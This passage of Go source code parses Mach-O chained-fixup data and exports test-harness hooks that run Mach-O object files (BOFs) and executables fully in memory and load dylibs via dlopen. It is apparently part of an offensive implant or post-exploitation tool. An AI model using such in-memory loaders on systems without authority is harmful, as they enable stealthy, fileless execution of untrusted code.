		size := le.Uint32(data[off+4 : off+8])
		if cmd == lcDyldChainedFixups {
			if int(off)+16 > len(data) {
				return nil, fmt.Errorf("fixups command truncated")
			}
			dataOff := le.Uint32(data[off+8 : off+12])
			dataSize := le.Uint32(data[off+12 : off+16])
			if int(dataOff+dataSize) > len(data) || dataSize < 24 {
				return nil, fmt.Errorf("fixups data out of bounds")
			}
			return data[dataOff : dataOff+dataSize], nil
		}
		off += size
	}
	return nil, fmt.Errorf("no LC_DYLD_CHAINED_FIXUPS (v1 requires -Wl,-fixup_chains, the modern default)")
}

// ------------------------------------------------------------------ */
/* exported hooks for the macho_script local test harness             */
/* ------------------------------------------------------------------ */

// ExecuteMachOObjectBytes runs a Mach-O object (BOF) from raw bytes.
func ExecuteMachOObjectBytes(obj, args []byte) (string, error) {
	return executeMachOObject(obj, args)
}

// ExecuteMachOExecutableBytes runs a MH_EXECUTE image fully in memory.
func ExecuteMachOExecutableBytes(data []byte) (string, error) {
	return executeMachOExecutableInMemory(data)
}

// LoadDylibBytes loads a dylib (temp file + dlopen, v1).
func LoadDylibBytes(data []byte) (string, error) {
	return runDylibModule(base64.StdEncoding.EncodeToString(data))
}

func le32(b []byte) uint32 {
	return uint32(b[0]) | uint32(b[1])<<8 | uint32(b[2])<<16 | uint32(b[3])<<24
}
